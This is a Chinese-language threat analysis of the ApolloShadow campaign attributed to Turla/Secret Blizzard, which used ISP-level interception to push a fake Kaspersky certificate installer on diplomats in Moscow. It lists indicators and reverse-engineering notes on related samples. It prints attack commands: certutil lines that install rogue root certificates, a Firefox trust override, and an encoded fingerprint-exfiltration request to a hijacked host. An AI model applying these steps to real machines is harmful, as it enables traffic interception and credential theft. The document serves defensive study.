# [APT] Turla（Secret Blizzard）ApolloShadow 运营商级中间人劫持诱导安装伪造卡巴斯基根证书事件

* **攻击类型**：运营商级中间人劫持（AiTM / Captive Portal 重定向）+ 伪造杀毒软件证书安装器（`CertificateDB.exe`）诱骗提权与恶意根证书植入（TLS/SSL 流量解密窃密）
* **活跃时间与地区**：至少自 **2024 年**起持续活跃，微软威胁情报于 **2025 年 2 月**观测并 **2025 年 7 月 31 日**披露；集中针对位于**俄罗斯莫斯科**的外国大使馆、外交机构及使用俄罗斯本地互联网服务商（ISP）的敏感组织。归因组织：**Secret Blizzard**（美国 CISA 归因为俄罗斯联邦安全局 FSB Center 16，与 `Turla`、`VENOMOUS BEAR`、`Uroburos`、`Snake`、`Blue Python`、`Wraith`、`ATG26`、`Waterbug` 重叠）。
* **涉事软件与样本**：
  * **核心恶意家族与伪装载体**：`ApolloShadow`（Microsoft Defender 检出名 `Trojan:Win64/ApolloShadow`），伪装文件名为 `CertificateDB.exe`（仿冒卡巴斯基反病毒软件 `Kaspersky Anti-Virus` 证书安装程序）。
  * **微软披露 IoC**：
    * 样本 SHA-256：`13fafb1ae2d5de024e68f2e2fc820bc79ef0690c40dbfd70246bcc394c52ea20`、`e94c00fde5bf749ae6db980eff492859d22cacb4bc941ad4ad047dca26fd5616`
    * 攻击者控域与 IP：`kav-certificates[.]info`、`45.61.149[.]109`
    * DNS 劫持伪装回调地址：`hxxp://timestamp.digicert[.]com/registered`（查询参数 `code` 与 `t`）
    * 二阶段脚本落地路径：`%TEMP%\edgB4ACD.vbs`（校验头 `MDERPWSAB64B`）
    * 持久化新增本地管理员账户：`UpdatusUser`
  * **关联本地已落盘 Turla 实样**：
    1. `3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea`（`Sandboxie.vbs`，`2025-09-29` 捕获，`1,742,813` B，Windows VBS 进程侦察与 WinHttp 忽略 TLS 校验外传实样；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_(Secret_Blizzard)_3ecb09e659bc_3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea.zip` 及 `payloads/Turla_(Secret_Blizzard)_3ecb09e659bcb500.vbs`）
    2. `d7e528b55b2eeb6786509664a70f641f14d0c13ceec539737eef26857355536e`（`nnas.ps1`，`2024-12-11` 捕获，`597,018` B，关联外传端点 `hxxps://citactica[.]com/wp-content/wp-login[.]php`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_Amadey_(UKR)_d7e528b55b2e_d7e528b55b2eeb6786509664a70f641f14d0c13ceec539737eef26857355536e.zip` 及 `payloads/Turla_Amadey_(UKR)_d7e528b55b2eeb67.ps1`）
    3. `d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8`（`macro_modified.vbs`，`2024-05-17` 捕获，`5,513` B，WMI `Win32_PingStatus` DNS 隧道域 `thedarktower[.]av[.]master[.]dns-cloud[.]net`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_(Secret_Blizzard)_d2fad7792897_d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.zip` 及 `payloads/Turla_(Secret_Blizzard)_d2fad779289732d1.vbs`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：ISP 级中间人劫持联网探测与 Captive Portal 重定向

* **行为序列与强迫交互**：
  1. **运营商网络出口级 AiTM 占位**：Secret Blizzard 依托俄罗斯境内 ISP/电信基础设施（微软评估其极可能借助俄罗斯国内合法监听系统 SORM 实现大规模流量拦截），将目标使馆终端置于强制网络门户（Captive Portal）之后。
  2. **劫持 Windows 联网状态探测**：受害主机自动触发 Windows 网络连接状态指示器（NCSI），向 `hxxp://www.msftconnecttest[.]com/connecttest.txt` 发起探测并收到异常无连接响应；随后系统自动弹出浏览器窗口访问 `hxxp://www.msftconnecttest[.]com/redirect`（正常应跳转至 `msn[.]com`）。
  3. **跳转至攻击者仿冒域名并触发下载提示**：攻击者在 AiTM 节点将重定向流量导向其控制的域名 `kav-certificates[.]info`（IP `45.61.149[.]109`），页面展示证书校验报错并提示目标下载执行伪装为卡巴斯基反病毒组件的 `CertificateDB.exe`（即 `ApolloShadow`）。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 受害终端在联网探测重定向被劫持至 `kav-certificates[.]info` 后，页面疑似向目标展示证书校验错误提示（certificate validation error），诱导目标下载并运行伪装为卡巴斯基（Kaspersky Anti-Virus）证书安装程序的 `CertificateDB.exe`。

#### 阶段 2：低权限主机指纹侦察、DNS 劫持回连与 UAC 提权诱导

* **行为序列与强迫交互**：
  1. **检查当前进程权限令牌**：`CertificateDB.exe` 运行后首先调用 `GetTokenInformationType` 检查 `TokenInformation` 是否包含 `TokenElevationTypeFull`。若当前非管理员完整权限，则进入低权限执行分支。
  2. **双层 Base64 编码采集网络指纹**：调用 `GetIpAddrTable` 提取受害主机 IP 与 MAC 地址表（例如 `172.29.162[.]128 00-15-5D-04-04-1C` 与 `127.0.0[.]1`），逐条 Base64 编码后以 `|\r\n` 拼接，再对整串执行第二次 Base64 编码。
  3. **利用合法域名伪装与 DNS 劫持拉取二阶段 VBS**：向 `hxxp://timestamp.digicert[.]com/registered` 发送带有硬编码 `code` 参数与编码后指纹 `t` 参数的 HTTP GET 请求（`timestamp.digicert.com` 为真实存在的 DigiCert 子域，但 `/registered` 路径并不存在）。Secret Blizzard 通过 AiTM DNS 操纵将该域名解析至攻击者 C2 IP，返回经编码的二阶段脚本。
  4. **内存动态解码落地执行 VBS**：`ApolloShadow` 使用硬编码常量对内存加密字符串执行 XOR 解码（使用后立即重新加密擦除痕迹），拼出 `%TEMP%\edgB4ACD.vbs`，校验响应前 12 字符是否匹配 `MDERPWSAB64B`，随后调用 `CreateProcessW` 启动 `wscript` 执行该脚本。
  5. **主动触发 UAC 弹窗诱导用户提权**：低权限分支末尾通过 `ShellExecuteA` 再次拉起自身，在受害者桌面弹出 Windows 用户账户控制（UAC）窗口，诱导用户点击授权最高权限。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * `ApolloShadow` 通过 `ShellExecuteA` 主动触发 Windows UAC 提权弹窗，向用户提示是否允许来自未知发布者的该应用对设备进行更改（ask the user if they want to allow this app from an unknown publisher to make changes），诱导受害者点击确认以完成“证书安装”。

![阶段 2 实景（报告原图）：Secret Blizzard AiTM 劫持 msftconnecttest 重定向投递恶意软件及 DNS 劫持 timestamp.digicert.com 全链路交互图](../assets/report_screenshots/p5_apt/www-microsoft-com-2fafdc0bfa_54b7206e.png)

#### 阶段 3：伪造进度窗掩护下的防火墙放行与企业根证书强植

* **行为序列与强迫交互**：
  1. **放宽主机网络发现与文件共享防火墙策略**：获得管理员权限后，`ApolloShadow` 通过两条路径将所有网络配置设为 `Private` 以降低后续横向移动难度：
     * 修改注册表 `SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles` 下各网络 GUID 的 `Category` 值为 `0`（重启后生效）；
     * 调用 COM 对象向防火墙注入规则串 `FirewallAPI.dll,-32752`（开启网络发现组）与 `FirewallAPI.dll,-28502`（开启文件和打印机共享组），立即生效。
  2. **展示伪造卡巴斯基证书安装进度窗**：恶意程序向用户前端弹出一个带有进度条的图形界面窗口，使受害者误以为正在正常安装安全软件证书。
  3. **静默写入系统与 Firefox 信任根证书**：后台线程将两枚恶意根证书写入 `%TEMP%\crt3C5C.tmp` 与 `crt53FF.tmp`，调用系统工具 `certutil.exe -f -Enterprise -addstore root` 与 `certutil.exe -f -Enterprise -addstore ca` 写入系统根证书与企业证书存储区后删除临时文件；同时查询注册表定位 Firefox 安装目录，写入 `wincert.js`（设置 `pref("security.enterprise_roots.enabled", true);`），强迫不默认信任系统证书库的 Firefox 同样信任攻击者根证书。
* **真实诱骗原话 / 界面文案**：

> **【伪装安装界面窗口标题】**
> * `"K Certificate Installation"`（K 证书安装——配合进度条伪装卡巴斯基反病毒证书安装过程）

#### 阶段 4：本地管理员后门建账与全量 HTTPS 流量解密窃密

* **行为序列与强迫交互**：
  1. **创建永不过期本地隐藏管理员账户**：`ApolloShadow` 在执行流最后一步调用 Windows API `NetUserAdd`，在受感染外交终端上创建名为 `UpdatusUser` 的本地管理员账号，配置硬编码密码并设为永不过期，建立独立持久化访问通道。
  2. **AiTM TLS/SSL 剥离与明文窃密**：凭借已植入且受 Chromium 系与 Firefox 浏览器信任的伪造根证书，Secret Blizzard 在运营商级 AiTM 节点对受害终端绝大部分 HTTPS 浏览流量实施 TLS/SSL 剥离与中间人解密，直接明文截获身份令牌（tokens）、登录凭据及外交敏感通信数据。

---

### 真实样本静态逆向与代码对抗特征

#### 1. Microsoft 披露 `ApolloShadow`（`CertificateDB.exe`）逆向核心指令与代码特征

* **权限令牌校验与双路径分支**：调用 `GetTokenInformationType` 校验 `TokenInformation` 是否具备 `TokenElevationTypeFull`；低权限走 `ShellExecuteA` 自拉起 UAC 提权，高权限走防火墙放行与根证书植入。
* **双重 Base64 网卡指纹外传载荷格式**：
  ```text
  "|MTcyLjI5LjE2Mi4xMjggMDAtMTUtNUQtMDQtMDQtMUM=|\r\n|MTI3LjAuMC4xIA==|\r\n"
  -> GET hxxp://timestamp.digicert[.]com/registered?code=DQBBBBBBBBBOBBBBBBBBBBgBBBBBBBBBny_t???????t=fE1UY3lMakk1TGpFMk1pNHhNamdnTURBdE1UVXROVVF0TURRdE1EUXRNVU09fA0KfE1USTNMakF1TUM0eElBPT18DQo=
  ```
* **COM 防火墙放行与 `certutil` / Firefox 根证书强植命令**：
  ```text
  FirewallAPI.dll,-32752   (启用 Network Discovery 规则组)
  FirewallAPI.dll,-28502   (启用 File and Printer Sharing 规则组)
  certutil.exe -f -Enterprise -addstore root "C:\Users\<username>\AppData\Local\Temp\crt3C5C.tmp"
  certutil.exe -f -Enterprise -addstore ca "C:\Users\<username>\AppData\Local\Temp\crt53FF.tmp"
  ```
  Firefox 偏好文件 `wincert.js` 写入内容：
  ```javascript
  pref("security.enterprise_roots.enabled", true);
  ```

#### 2. 关联本地已落盘 Turla 实样静态核验

1. **`Sandboxie.vbs`（`3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea`，`2025-09-29`，`1,742,813` B）**：
   * 伪装安全隔离软件 `Sandboxie` 命名的 1.74 MB 纯文本 VBS 脚本（可打印字符比例 `1.0`）。
   * 头部通过 `CreateObject("HtmlFile")` 写入 HTML 文档实现 XOR 解密；尾部通过 `WScript.Network` 采集主机名/用户名/域，并以 WMI 查询 `"Select * from Win32_Process"` 枚举全机运行进程；实例化 `WinHttp.WinHttpRequest.5.1` 并显式设置 `Option(4) = 13056`（`0x3300` 位掩码忽略全部 TLS 证书错误）向运行时拼接的 C2 地址发起明文 POST 外传。
2. **`nnas.ps1`（`d7e528b55b2eeb6786509664a70f641f14d0c13ceec539737eef26857355536e`，`2024-12-11`，`597,018` B）**：
   * 纯文本 PowerShell 脚本（可打印字符比例 `1.0`），内嵌 `TVqQAAMAAAAEAAAA`（MZ/PE 文件头）超长 Base64 载荷，解码落地 `av.exe` 并立即执行（`./av.exe *>&1`），同时调用 `Get-ChildItem` 采集目录信息，统一经 Base64 编码后通过 `Invoke-RestMethod -Method Post` 外传至被攻陷 WordPress 站点的伪登录端点 `hxxps://citactica[.]com/wp-content/wp-login[.]php`（注：外层脚本静态核验仅见载荷释放与回传逻辑，内嵌 PE 二进制未独立解包）。
3. **`macro_modified.vbs`（`d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8`，`2024-05-17`，`5,513` B）**：
   * 声明 `Option VBASupport 1` 与 `Sub Document_Open()`（同时兼容 Microsoft Office 与 LibreOffice）。
   * 在 `Document_Open()` 中创建 `winmgmts://./root/cimv2` 对象执行 `Win32_PingStatus` 查询，将计算机名逐字符三位十进制编码拼入硬编码子域 `thedarktower[.]av[.]master[.]dns-cloud[.]net` 实现仅依赖 ICMP/DNS 的隐蔽隧道外传；同时检测 `Gpg4winFolder` 下的 `gpgol.dll` 与 `tempkeys.dat`，向注册表 `HKCU\SOFTWARE\Microsoft\Office\Outlook\Addins\GNU.GpgOL\LoadBehavior` 写入 `REG_DWORD` 滥用 Outlook GPG 插件。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Microsoft Security Blog: Secret Blizzard's AiTM Campaign Against Diplomats](https://www.microsoft.com/en-us/security/blog/2025/07/31/frozen-in-transit-secret-blizzards-aitm-campaign-against-diplomats)
* **真实下载样本**：
  * `Turla (Secret Blizzard)` `Sandboxie.vbs`：MalwareBazaar 归档 SHA-256 [`3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea`](https://bazaar.abuse.ch/sample/3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea/)（本地归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_(Secret_Blizzard)_3ecb09e659bc_3ecb09e659bcb500f9f40d022579a09acb11aec3a92c03e7d3fd2e56982d9eea.zip`；本地解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla_(Secret_Blizzard)_3ecb09e659bcb500.vbs`）
  * `Turla / Amadey (UKR)` `nnas.ps1`：MalwareBazaar 归档 SHA-256 [`d7e528b55b2eeb6786509664a70f641f14d0c13ceec539737eef26857355536e`](https://bazaar.abuse.ch/sample/d7e528b55b2eeb6786509664a70f641f14d0c13ceec539737eef26857355536e/)（本地归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_Amadey_(UKR)_d7e528b55b2e_d7e528b55b2eeb6786509664a70f641f14d0c13ceec539737eef26857355536e.zip`；本地解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla_Amadey_(UKR)_d7e528b55b2eeb67.ps1`）
  * `Turla (Secret Blizzard)` `macro_modified.vbs`：MalwareBazaar 归档 SHA-256 [`d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8`](https://bazaar.abuse.ch/sample/d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8/)（本地归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Turla_(Secret_Blizzard)_d2fad7792897_d2fad779289732d1edf932b62278eb3090eb814d624f2e0a4fbbc613495c55e8.zip`；本地解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Turla_(Secret_Blizzard)_d2fad779289732d1.vbs`）
